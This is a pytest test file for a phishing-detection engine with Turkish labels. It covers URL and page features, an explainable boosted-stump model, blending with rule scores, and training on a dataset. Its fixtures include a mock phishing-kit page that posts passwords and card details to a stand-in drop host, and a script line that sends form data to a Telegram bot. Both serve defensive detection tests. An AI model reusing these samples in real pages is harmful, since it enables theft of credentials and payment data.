"""Issue #8: features, the boosted-stump model, its exact explanations and the engine blend."""
import json
import math
from datetime import UTC, datetime, timedelta

import numpy as np
import pytest

from app import cli
from modules.dataset import evaluate
from modules.dataset import model as trainer
from modules.dataset.store import Sample, Store
from modules.engine import model as engine_model
from modules.engine import score as engine
from modules.engine.features import extract, label
from modules.engine.page_signals import Page
from modules.engine.signals import Signal, parse

NOW = datetime(2026, 12, 9, 12, tzinfo=UTC)
KIT = ('<html><head><title>Hesap Doğrulama</title></head><body><form action="https://drop-{i}.top/post.php" method="post">'
       '<input name="user{i}"><input type="password" name="pw{i}"><input name="cc-number" placeholder="Kart numarası">'
       '<input name="cvv"></form><a href="#">x</a><a href="#">y</a></body></html>')
NEWS = ('<html><head><title>{name} Haber</title></head><body><h1>Gündem</h1>' + '<p>Ekonomi ve spor haberleri. </p>' * 30 +
        '<a href="/spor">Spor</a><a href="/ekonomi">Ekonomi</a><script src="/app.js"></script></body></html>')


# ── features ─────────────────────────────────────────────────────────

def test_url_and_page_features_of_a_kit_page():
    t = parse('https://secure-login-verify.top/giris/index.php')
    x = extract(t, Page(t.url, 200, KIT.format(i=1)), [Signal('password_form', 20, 'x')], created=NOW - timedelta(days=2), now=NOW)
    assert x['suspicious_tld'] == 1 and x['host_hyphens'] == 2 and x['url_words'] >= 3
    assert x['password_fields'] == 1 and x['card_fields'] == 2 and x['forms'] == 1
    assert x['form_offsite'] == 1 and x['form_php'] == 1 and x['empty_links'] == 1.0
    assert x['domain_age_days'] == 2 and x['page_missing'] == 0 and x['sig:password_form'] == 1


def test_page_features_of_an_ordinary_site():
    t = parse('https://gazete.com.tr/')
    x = extract(t, Page(t.url, 200, NEWS.format(name='Gazete')), [], now=NOW)
    assert x['password_fields'] == 0 and x['form_offsite'] == 0 and x['title_names_site'] == 1
    assert x['external_resources'] == 0 and x['text_length'] > 5 and x['domain_age_days'] == -1


def test_missing_page_and_redirect_and_the_model_signal_is_not_a_feature():
    x = extract(parse('http://1.2.3.4/a'), None, [Signal('ml_model', 3, 'x'), Signal('new_domain', 20, 'x')], redirected=True)
    assert x['page_missing'] == 1 and x['ip_host'] == 1 and x['cross_site_redirect'] == 1
    assert 'sig:ml_model' not in x and x['sig:new_domain'] == 1


def test_offsite_telegram_exfil_is_seen():
    t = parse('https://kargo-takip.top/')
    html = '<form action="/send"><input name="tel"></form><script>fetch("https://api.telegram.org/bot1/sendMessage")</script>'
    x = extract(t, Page(t.url, 200, html), [])
    assert x['form_telegram'] == 1 and x['form_offsite'] == 0 and x['scripts'] == 1


def test_every_feature_has_a_turkish_label():
    t = parse('https://a-b.top/x')
    for name in extract(t, Page(t.url, 200, KIT.format(i=1)), [], created=NOW, now=NOW):
        assert label(name) != name, name
    assert label('sig:cloaking') == '“cloaking” kuralı'


# ── boosting and exact explanations ──────────────────────────────────

def _toy(n=200, seed=0):
    rng = np.random.default_rng(seed)
    x = rng.normal(size=(n, 3))
    y = (x[:, 0] + 0.3 * rng.normal(size=n) > 0).astype(float)   # only feature 0 matters
    return x, y


def test_stumps_learn_the_informative_feature():
    x, y = _toy()
    base, stumps = trainer.fit_stumps(x, y, rounds=60)
    used = [j for j, *_ in stumps]
    assert used.count(0) > 0.8 * len(used)
    acc = ((trainer._raw(x, base, stumps) > 0) == y).mean()
    assert acc > 0.9


def test_contributions_add_up_exactly_to_the_margin():
    x, y = _toy()
    rows = [trainer.Row(Sample(f'https://s{i}.top/', int(y[i]), 'test', NOW.isoformat()), {'a': x[i, 0], 'b': x[i, 1], 'c': x[i, 2]}, 0)
            for i in range(len(y))]
    m = trainer.train(rows)
    xs = trainer.matrix(rows, m.features)
    raw = trainer._raw(xs, 0.0, m.stumps) + m.base - sum(m.centers)
    for i in (0, 5, 17):
        assert m.margin(rows[i].x) == pytest.approx(m.base + sum(m.contributions(rows[i].x).values()))
        assert m.margin(rows[i].x) == pytest.approx(raw[i])
    # Centred: on average over the training data every feature contributes zero.
    assert np.mean([m.contributions(r.x).get('a', 0.0) for r in rows]) == pytest.approx(0, abs=1e-9)
    assert m.features[0] == 'a' and 'a' in m.features


def test_platt_scaling_is_calibrated_on_separable_margins():
    margin = np.array([-3.0, -2, -1, 1, 2, 3] * 10)
    y = (margin > 0).astype(float)
    a, b = trainer.fit_platt(margin, y)
    p = trainer._sigmoid(a * margin + b)
    assert a > 0 and p[margin > 0].min() > 0.7 and p[margin < 0].max() < 0.3


def test_blend_is_zero_when_rules_are_already_perfect():
    rows = [trainer.Row(Sample(f'https://s{i}.top/', i % 2, 'test', NOW.isoformat()), {'noise': float(i % 7)}, 90 if i % 2 else 5)
            for i in range(90)]
    assert trainer.train(rows).blend == 0.0


def test_blend_rises_when_the_model_fixes_rule_false_alarms():
    # Rules flag every page; a page feature separates the classes perfectly.
    rows = [trainer.Row(Sample(f'https://s{i}.top/', i % 2, 'test', NOW.isoformat()), {'password_fields': float(i % 2)}, 50)
            for i in range(90)]
    m = trainer.train(rows)
    assert m.blend >= 0.5
    phish, legit = {'password_fields': 1.0}, {'password_fields': 0.0}
    assert m.probability(phish) > 0.8 > 0.2 > m.probability(legit)


def _model(blend=0.5):
    return engine_model.Model(['password_fields', 'domain_age_days'], [(0, 0.5, -1.0, 2.0), (1, 30.0, 1.5, -0.5)],
                              0.0, [0.5, 0.5], (1.0, 0.0), blend, {})


def test_explanation_names_the_top_features_in_turkish():
    m = _model()
    x = {'password_fields': 1.0, 'domain_age_days': 3.0}
    assert [f for f, _ in engine_model.explain(m, x)] == ['password_fields', 'domain_age_days']
    text = engine_model.reason(m, x, 88)
    assert '%88' in text and 'riski artıran' in text and 'şifre alanı' in text and 'alan adının yaşı (gün) (3 gün)' in text
    safe = engine_model.reason(m, {'password_fields': 0.0, 'domain_age_days': 4000.0}, 4)
    assert 'riski azaltan' in safe


def test_model_signal_moves_the_total_to_the_blended_risk():
    m = _model(blend=0.5)
    x = {'password_fields': 1.0, 'domain_age_days': 3.0}
    p = m.probability(x)
    for rule_total in (0.0, 20.0, -15.0):
        s = engine_model.model_signal(m, x, rule_total, engine.K)
        rule_risk = 100 * (1 - math.exp(-max(rule_total, 0) / engine.K))
        assert engine.squash(rule_total + s.weight) == round(0.5 * rule_risk + 50 * p)
        assert s.code == 'ml_model' and s.group == 'content'
    quiet = engine_model.model_signal(_model(blend=0.0), x, 20.0, engine.K)
    assert quiet.weight == pytest.approx(0, abs=0.01) and '%' in quiet.reason, 'blend 0 only explains'


def test_model_file_round_trip_and_bad_files(tmp_path):
    path = tmp_path / 'model.json'
    assert engine_model.load(path) is None
    path.write_text(json.dumps(_model().to_json()))
    loaded = engine_model.load(path)
    assert loaded is not None and loaded.stumps == _model().stumps and loaded.blend == 0.5
    path.write_text(json.dumps({**_model().to_json(), 'version': 99}))
    import os
    os.utime(path, (1, 1))
    assert engine_model.load(path) is None, 'another version is ignored, the rules still run'


# ── engine ───────────────────────────────────────────────────────────

def _install(m):
    engine_model.MODEL_FILE.parent.mkdir(parents=True, exist_ok=True)
    engine_model.MODEL_FILE.write_text(json.dumps(m.to_json()))


def test_engine_adds_the_model_signal_only_with_a_model_file():
    fetch = lambda u: Page(u, 200, KIT.format(i=1))  # noqa: E731
    _, before, _, _ = engine.collect_url('https://verify-acc.top/', fetch=fetch, rdap=lambda r: None)
    assert 'ml_model' not in {s.code for s in before}
    _install(_model(blend=1.0))
    _, after, _, _ = engine.collect_url('https://verify-acc.top/', fetch=fetch, rdap=lambda r: None)
    sig = {s.code: s for s in after}['ml_model']
    assert 'şifre alanı' in sig.reason
    _, without, _, _ = engine.collect_url('https://verify-acc.top/', fetch=fetch, rdap=lambda r: None, model=False)
    assert 'ml_model' not in {s.code for s in without}


def test_trusted_sites_never_reach_the_model():
    _install(_model(blend=1.0))
    _, signals, _, _ = engine.collect_url('https://www.google.com/', fetch=lambda u: Page(u, 200, KIT.format(i=1)), rdap=lambda r: None)
    assert 'ml_model' not in {s.code for s in signals}


def test_analyze_url_risk_follows_the_blend():
    fetch = lambda u: Page(u, 200, NEWS.format(name='Haberler'))  # noqa: E731
    rule_only = engine.analyze_url('https://haberler-sitesi.com/', fetch=fetch, rdap=lambda r: NOW - timedelta(days=4000), use_lists=False)
    m = engine_model.Model(['password_fields'], [(0, 0.5, 4.0, 4.0)], 4.0, [4.0], (1.0, 0.0), 1.0, {})  # always ~98%
    _install(m)
    # No evidence at all: the model may not call an ordinary site suspicious (chain.circumstantial).
    alone = engine.analyze_url('https://haberler-sitesi.com/', fetch=fetch, rdap=lambda r: NOW - timedelta(days=4000), use_lists=False)
    assert alone.risk == rule_only.risk < 30
    # With some evidence (a suspicious ending) it decides how much that is worth.
    blended = engine.analyze_url('https://haberler-sitesi.top/', fetch=fetch, rdap=lambda r: NOW - timedelta(days=4000), use_lists=False)
    assert blended.risk > 90 and any(s['code'] == 'ml_model' for s in blended.signals)


# ── training on a dataset ────────────────────────────────────────────

def _store(tmp_path, n=160, days=8):
    store = Store(tmp_path / 'ds')
    for i in range(n):
        day = (NOW - timedelta(days=days - 1 - i * days // n)).isoformat()
        if i % 2:
            url = f'https://verify-{i}-account.top/login'
            store.add(Sample(url, 1, 'openphish', day, 200, url, KIT.format(i=i)))
        else:
            url = f'https://haber{chr(97 + i % 26)}{i}.com.tr/'
            store.add(Sample(url, 0, 'tranco', day, 200, url, NEWS.format(name=f'haber{chr(97 + i % 26)}{i}')))
    return store


def test_build_refuses_with_too_little_data(tmp_path):
    report = trainer.build(_store(tmp_path, n=20))
    assert report.model is None and 'Yetersiz veri' in report.reason
    assert trainer.describe(report) == report.reason


def test_build_fits_on_the_tuning_half_and_checks_newest_days(tmp_path):
    store = _store(tmp_path)
    report = trainer.build(store)
    assert report.model is not None
    tune = [s for s in evaluate.usable(store) if not evaluate.held_out(s.url)]
    assert report.model.meta['samples'] == len(tune), 'held-out samples never train the model'
    tc = report.time_check
    assert tc is not None and tc['test'] >= 2 * trainer.MIN_TEST_PER_CLASS
    assert set(tc) >= {'rules', 'model_only', 'combined', 'cutoff'}
    assert report.held_out is not None and report.held_out['combined']['detection_30'] >= 0.9
    text = trainer.describe(report)
    assert 'Zaman bazlı kontrol' in text and 'Ayrılmış yarı' in text and 'Sonuç:' in text


def test_time_split_trains_on_old_tuning_rows_and_tests_on_new_held_out_rows(tmp_path):
    rows = trainer.rows_for(evaluate.usable(_store(tmp_path)))
    old, new = trainer.time_split(rows)
    assert max(r.sample.captured_at for r in old) < min(r.sample.captured_at for r in new)
    assert not any(evaluate.held_out(r.sample.url) for r in old) and all(evaluate.held_out(r.sample.url) for r in new)
    assert trainer.time_split([]) == ([], [])


def test_acceptance_needs_halved_false_alarms_and_no_lost_detection():
    def rep(rules, combined):
        return trainer.Report(None, '', {'rules': rules, 'combined': combined}, None)
    r = {'detection_30': 0.9, 'false_positive_30': 0.10}
    assert trainer.accepted(rep(r, {'detection_30': 0.9, 'false_positive_30': 0.05}))
    assert not trainer.accepted(rep(r, {'detection_30': 0.89, 'false_positive_30': 0.0}))
    assert not trainer.accepted(rep(r, {'detection_30': 0.95, 'false_positive_30': 0.06}))
    zero = {'detection_30': 0.9, 'false_positive_30': 0.0}
    assert trainer.accepted(rep(zero, zero))
    assert not trainer.accepted(trainer.Report(None, '', None, None))


def test_cli_trains_and_saves_only_when_asked(tmp_path, monkeypatch, capsys):
    store = _store(tmp_path)
    monkeypatch.setattr(trainer, 'Store', lambda: store)
    assert cli.main(['dataset-train', '--model']) == 0
    assert not engine_model.MODEL_FILE.exists()
    assert cli.main(['dataset-train', '--model', '--apply', '--force']) == 0
    assert 'model.json' in capsys.readouterr().out
    saved = engine_model.load()
    assert saved is not None and saved.meta['samples'] > 0
    # The engine now explains a kit page with the model's own words.
    _, signals, _, _ = engine.collect_url('https://verify-9-account.top/login', fetch=lambda u: Page(u, 200, KIT.format(i=9)),
                                          rdap=lambda r: None)
    assert 'Öğrenilmiş model' in {s.code: s for s in signals}['ml_model'].reason


def test_cli_reports_missing_data(tmp_path, monkeypatch, capsys):
    monkeypatch.setattr(trainer, 'Store', lambda: Store(tmp_path / 'empty'))
    assert cli.main(['dataset-train', '--model']) == 1
    assert 'Yetersiz veri' in capsys.readouterr().out
